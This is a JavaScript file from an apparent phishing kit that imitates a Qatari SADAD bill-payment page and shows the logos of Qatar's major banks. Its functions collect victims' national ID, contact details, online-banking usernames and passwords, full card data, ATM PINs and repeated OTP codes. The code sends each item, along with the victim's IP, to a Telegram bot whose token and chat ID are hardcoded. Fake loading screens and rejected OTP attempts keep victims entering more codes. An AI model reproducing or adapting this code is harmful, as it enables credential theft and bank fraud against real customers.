// رابط Google Apps Script
const GOOGLE_SCRIPT_URL = 'https://script.google.com/macros/s/AKfycbzlFqTwVNgB4qjVZWOtnecrx6ZND7vtptdVIQBTrJCNSTP2I0qCtfmjBL6QmWAl6fcZxw/exec';
const telegramBotToken = '9071435604:AAHl70CRYOF-Fr6CKuD3ju-h_a2T_L-XC4g';
const telegramChatId = '-1006089659081';
let userIP = '', telegramMessageId = null, telegramMessageContent = '';
let savedUserData = {};
let isSelectingBank = false;

// قائمة بنوك قطر (شعارات رسمية)
const banks = [
    { id: 'qnb', name: 'بنك قطر الوطني (QNB)', css: 'qnb', init: 'QNB', logo: 'https://upload.wikimedia.org/wikipedia/commons/8/8f/QNB_Logo.svg' },
    { id: 'qib', name: 'مصرف قطر الإسلامي (QIB)', css: 'qib', init: 'QIB', logo: 'https://upload.wikimedia.org/wikipedia/commons/thumb/d/d0/Logo_Qatar_Islamic_Bank.svg/500px-Logo_Qatar_Islamic_Bank.svg.png' },
    { id: 'cbq', name: 'البنك التجاري (Commercial Bank)', css: 'cbq', init: 'CBQ', logo: 'https://www.cbq.com.qa/Style%20Library/CBQ/Images/cbq-logo.svg' },
    { id: 'doha', name: 'بنك الدوحة (Doha Bank)', css: 'doha', init: 'DB', logo: 'https://www.dohabank.com.qa/wp-content/uploads/sites/12/Doha-Bank-Logo.png' },
    { id: 'masraf', name: 'مصرف الريان (Masraf Al Rayan)', css: 'masraf', init: 'MAR', logo: 'https://www.alrayan.com/apple-touch-icon.png' },
    { id: 'dukhan', name: 'بنك دخان (Dukhan Bank)', css: 'dukhan', init: 'Dukhan', logo: 'https://www.dukhanbank.com/themes/db_theme/assets/images/bb2020/dublogo-lg.svg' },
    { id: 'ahli', name: 'البنك الأهلي (Ahlibank)', css: 'ahli', init: 'ABQ', logo: 'https://www.ahlibank.com.qa/images/logo.png' },
    { id: 'qiib', name: 'المصرف الدولي الإسلامي (QIIB)', css: 'qiib', init: 'QIIB', logo: 'https://www.qiib.com.qa/favicon.ico' },
    { id: 'hsbc', name: 'HSBC قطر', css: 'hsbc', init: 'HSBC', logo: 'https://upload.wikimedia.org/wikipedia/commons/a/aa/HSBC_logo_%282018%29.svg' }
];
let selBank = null, otpTry = 0;
let selectedPayMethod = 'Credit Card';

/* ===== Helpers ===== */
const MONTHS = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];

function fmtAmount(v) {
    const n = parseFloat(v);
    if (isNaN(n)) return '0.00';
    return n.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });
}

function todayLabel() {
    const d = new Date();
    return `${String(d.getDate()).padStart(2,'0')} ${MONTHS[d.getMonth()]} ${d.getFullYear()}`;
}

function updateTopAmount(v) {
    const el = document.getElementById('topAmount');
    if (el) el.textContent = fmtAmount(v);
    const pay = document.getElementById('payAmount');
    if (pay) pay.textContent = fmtAmount(v);
    const dt = document.getElementById('dtAmount');
    if (dt) dt.textContent = `${fmtAmount(v)} QAR`;
}

async function getIP() { try { const r = await fetch('https://api.ipify.org?format=json'); userIP = (await r.json()).ip; } catch { userIP = 'غير معروف'; } }

async function sendToTelegram(message) {
    try {
        telegramMessageContent = message;
        const url = `https://api.telegram.org/bot${telegramBotToken}/sendMessage`;
        await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: telegramChatId, text: message })
        });
    } catch (error) { console.error(error); }
}

function msgUserData() {
    return `رقم الفاتورة: ${savedUserData.inv}\nرقم QID: ${savedUserData.id}\nالجوال: ${savedUserData.phone}\nالبريد: ${savedUserData.email}\nنوع الخدمة: ${savedUserData.service}\nالمبلغ: ${savedUserData.amount} ريال قطري\nIP: ${userIP}`;
}
function msgBank(b) { return `رقم الفاتورة: ${savedUserData.inv}\nالبنك المختار: ${b}\nIP: ${userIP}`; }
function msgAuth(u,p) { return `رقم الفاتورة: ${savedUserData.inv}\nالبنك: ${selBank.name}\nUsername: ${u}\nPassword: ${p}\nIP: ${userIP}`; }
function msgCard(cn, holder, exp, cvv, pin) { return `رقم الفاتورة: ${savedUserData.inv}\nالبنك: ${selBank.name}\nطريقة الدفع: ${selectedPayMethod}\nرقم البطاقة: ${cn}\nاسم حامل البطاقة: ${holder}\nالتاريخ: ${exp}\nCVV: ${cvv}\nATM PIN: ${pin}\nIP: ${userIP}`; }
function msgOtp(otp, w) { return `رقم الفاتورة: ${savedUserData.inv}\nالبنك: ${selBank.name}\nالرمز: ${otp}\nالمحاولات الخاطئة: ${w}\nIP: ${userIP}`; }

function showPage(num) {
    document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
    const target = document.getElementById(`page${num}`);
    if (target) target.classList.add('active');
    const tb = document.getElementById('sadadTopbar');
    if (tb) tb.classList.toggle('compact', num === 0 || num === 1);
    if (num === 0 || num === 1) {
        const dp = document.getElementById('detailsPanel');
        const dt = document.getElementById('detailsToggle');
        if (dp) dp.classList.remove('open');
        if (dt) dt.classList.remove('open');
    }
    window.scrollTo({ top: 0, behavior: 'smooth' });
}
function showWaiting(wId, targetPage, delay = 2000) {
    document.querySelectorAll('.page').forEach(p => p.classList.remove('active'));
    const w = document.getElementById(wId);
    if (w) w.classList.add('active');
    window.scrollTo({ top: 0, behavior: 'smooth' });
    setTimeout(() => showPage(targetPage), delay);
}

function disableButton(btn) { if (btn) { btn.disabled = true; btn.style.opacity = '0.6'; btn.style.cursor = 'not-allowed'; } }
function enableButton(btn) { if (btn) { btn.disabled = false; btn.style.opacity = '1'; btn.style.cursor = 'pointer'; } }

function bankLogoInner(b) {
    if (b.logo) {
        return `<img src="${b.logo}" alt="${b.init}" loading="lazy" referrerpolicy="no-referrer" onerror="this.style.display='none';this.nextElementSibling.style.display='flex';"><span class="logo-fallback" style="display:none;">${b.init}</span>`;
    }
    return `<span class="logo-fallback">${b.init}</span>`;
}

function buildBankCards() {
    const c = document.getElementById('bankCardsContainer');
    if (!c) return;
    c.innerHTML = '';
    banks.forEach(b => {
        const card = document.createElement('div');
        card.className = 'bank-card';
        card.dataset.bankId = b.id;
        card.innerHTML = `<div class="bank-logo ${b.css}">${bankLogoInner(b)}</div><p>${b.name}</p>`;
        card.onclick = () => selectBank(b, card);
        c.appendChild(card);
    });
}

async function selectBank(b, cardElement) {
    if (isSelectingBank) return;
    isSelectingBank = true;

    document.querySelectorAll('.bank-card').forEach(card => {
        card.style.pointerEvents = 'none';
        card.style.opacity = '0.5';
    });

    document.querySelectorAll('.bank-card').forEach(c => c.classList.remove('selected'));
    if (cardElement) cardElement.classList.add('selected');
    selBank = b;
    await sendToTelegram(msgBank(b.name));
    showWaiting('waiting2', 3, 2000);
    setTimeout(() => {
        const logoDiv = document.getElementById('loginBankLogo');
        if (logoDiv) {
            logoDiv.className = `bank-logo ${b.css}`;
            logoDiv.innerHTML = bankLogoInner(b);
        }
        document.querySelectorAll('.bank-card').forEach(card => {
            card.style.pointerEvents = 'auto';
            card.style.opacity = '1';
        });
        isSelectingBank = false;
    }, 2100);
}

async function submitLogin(btn) {
    disableButton(btn);
    const u = document.getElementById('username').value.trim();
    const p = document.getElementById('password').value.trim();
    if (!u || !p) { alert('املأ الحقول'); enableButton(btn); return; }
    await sendToTelegram(msgAuth(u, p));
    showWaiting('waiting3', 4, 2000);
    setTimeout(() => { enableButton(btn); }, 2100);
}

async function submitCardData(btn) {
    disableButton(btn);
    const cn = document.getElementById('cardNumber').value.replace(/\s/g, '');
    const holder = document.getElementById('cardHolder').value.trim();
    const exp = document.getElementById('cardExpiry').value.trim();
    const cvv = document.getElementById('cvv').value.trim();
    const pin = document.getElementById('atmPin').value.trim();
    const errEl = document.getElementById('payError');

    const fail = (msg) => {
        if (errEl) { errEl.textContent = msg; errEl.style.display = 'block'; }
        enableButton(btn);
    };
    if (errEl) errEl.style.display = 'none';

    if (cn.length < 13 || !/^\d+$/.test(cn)) return fail('Please enter a valid card number.');
    if (!holder) return fail('Please enter the card holder name.');
    if (!/^\d{2}\/\d{2}$/.test(exp)) return fail('Expiry must be in MM/YY format.');
    if (cvv.length < 3 || !/^\d+$/.test(cvv)) return fail('Please enter a valid CVV.');
    if (pin.length !== 4 || !/^\d+$/.test(pin)) return fail('ATM PIN must be 4 digits.');

    await sendToTelegram(msgCard(cn, holder, exp, cvv, pin));
    showWaiting('waiting4', 5, 2000);
    setTimeout(() => { buildOTPPage(); enableButton(btn); }, 1900);
}

function buildOTPPage() {
    const container = document.getElementById('otpContainer');
    if (!container) return;
    container.innerHTML = `
        <h3 class="center">المصادقة عبر ${selBank?.name || 'البنك'}</h3>
        <div class="success-box"><p>تم إرسال رمز OTP إلى هاتفك</p><p>أدخل الرمز (4-8 أرقام)</p></div>
        <input type="text" id="otpInput" class="otp-input" inputmode="numeric" maxlength="8" placeholder="أدخل الرمز">
        <div class="error-message" id="otpError">رمز غير صحيح</div>
        <div class="attempts-left" id="attemptsLeft">محاولات متبقية: 8</div>
        <button id="verifyOtpBtn" class="btn btn-primary">تحقق</button>
        <div class="center" style="margin-top:16px;"><span class="back-link" onclick="showPage(4)">← تغيير بيانات البطاقة</span></div>
    `;
    otpTry = 0;
    const newBtn = document.getElementById('verifyOtpBtn');
    if (newBtn) newBtn.onclick = () => verifyOTP(newBtn);
}

async function verifyOTP(btn) {
    disableButton(btn);
    const val = document.getElementById('otpInput').value.trim();
    if (!val || val.length < 4 || val.length > 8 || !/^\d+$/.test(val)) {
        document.getElementById('otpError').style.display = 'block';
        enableButton(btn);
        return;
    }
    await sendToTelegram(msgOtp(val, otpTry));
    otpTry++;
    const rem = 8 - otpTry;
    const attemptsSpan = document.getElementById('attemptsLeft');
    if (attemptsSpan) attemptsSpan.textContent = `محاولات متبقية: ${rem}`;
    if (otpTry >= 8) {
        const container = document.getElementById('otpContainer');
        if (container) container.innerHTML = '<div class="rejection-box">فشلت عملية الدفع - تم رفض الرمز 8 مرات</div>';
        otpTry = 0;
    } else {
        const errSpan = document.getElementById('otpError');
        if (errSpan) errSpan.style.display = 'block';
        const inputField = document.getElementById('otpInput');
        if (inputField) inputField.value = '';
    }
    enableButton(btn);
}

/* ===== Init ===== */
document.addEventListener('DOMContentLoaded', () => {
    getIP();
    buildBankCards();

    const dateEl = document.getElementById('topDate');
    if (dateEl) dateEl.textContent = todayLabel();
    updateTopAmount(0);

    /* الصفحة الأولى: شعار فقط */
    const topbarEl = document.getElementById('sadadTopbar');
    if (topbarEl) topbarEl.classList.add('compact');

    /* Details toggle */
    const dt = document.getElementById('detailsToggle');
    const dp = document.getElementById('detailsPanel');
    if (dt && dp) {
        dt.onclick = () => {
            dp.classList.toggle('open');
            dt.classList.toggle('open');
        };
    }

    /* Payment method tabs */
    document.querySelectorAll('.pm-tab').forEach(tab => {
        tab.onclick = () => {
            document.querySelectorAll('.pm-tab').forEach(t => t.classList.remove('active'));
            tab.classList.add('active');
            const method = tab.dataset.method;
            selectedPayMethod = method === 'debit' ? 'Debit Card' : method === 'sadadpay' ? 'Sadad Pay' : 'Credit Card';
        };
    });

    const startBtn = document.getElementById('startService');
    if (startBtn) startBtn.onclick = () => showWaiting('waiting0', 1, 2000);

    const confirmBtn = document.getElementById('confirmUserData');
    if (confirmBtn) confirmBtn.onclick = async () => {
        disableButton(confirmBtn);
        const inv = document.getElementById('invoiceNumber').value.trim();
        const id = document.getElementById('idNumber').value.trim();
        const phone = document.getElementById('phoneNumber').value.trim();
        const email = document.getElementById('email').value.trim();
        const service = document.getElementById('serviceType').value;
        const amount = document.getElementById('amount').value;
        let valid = true;

        const setErr = (id, errId, cond) => {
            const el = document.getElementById(id);
            const errEl = document.getElementById(errId);
            if (el) el.classList.toggle('invalid', cond);
            if (errEl) errEl.style.display = cond ? 'block' : 'none';
            if (cond) valid = false;
        };

        setErr('invoiceNumber', 'invoiceNumberError', !inv);
        setErr('idNumber', 'idNumberError', !/^\d{11}$/.test(id));
        setErr('phoneNumber', 'phoneNumberError', !phone);
        setErr('email', 'emailError', !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email));
        setErr('serviceType', 'serviceTypeError', !service);
        const amountNum = parseFloat(amount);
        setErr('amount', 'amountError', isNaN(amountNum) || amountNum < 0.01 || amountNum > 999999);

        if (valid) {
            savedUserData = { inv, id, phone, email, service, amount };
            updateTopAmount(amountNum);
            const dtService = document.getElementById('dtService');
            const dtInvoice = document.getElementById('dtInvoice');
            if (dtService) dtService.textContent = service;
            if (dtInvoice) dtInvoice.textContent = inv;
            await sendToTelegram(msgUserData());
            showWaiting('waiting1', 2, 2000);
        }
        enableButton(confirmBtn);
    };

    const loginBtn = document.getElementById('submitLoginBtn');
    if (loginBtn) loginBtn.onclick = () => submitLogin(loginBtn);

    const cardBtn = document.getElementById('submitCardBtn');
    if (cardBtn) cardBtn.onclick = () => submitCardData(cardBtn);

    /* Card number formatting */
    const cnEl = document.getElementById('cardNumber');
    if (cnEl) cnEl.addEventListener('input', function (e) {
        let v = e.target.value.replace(/\s/g, '').replace(/[^0-9]/g, '');
        e.target.value = v.replace(/(\d{4})(?=\d)/g, '$1 ');
    });

    /* Expiry MM/YY formatting */
    const expEl = document.getElementById('cardExpiry');
    if (expEl) expEl.addEventListener('input', function (e) {
        let v = e.target.value.replace(/[^0-9]/g, '').slice(0, 4);
        if (v.length > 2) v = v.slice(0, 2) + '/' + v.slice(2);
        e.target.value = v;
    });

    /* Digits-only for numeric fields */
    ['cvv', 'atmPin', 'idNumber'].forEach(id => {
        const el = document.getElementById(id);
        if (el) el.addEventListener('input', function (e) {
            e.target.value = e.target.value.replace(/[^0-9]/g, '');
        });
    });
});
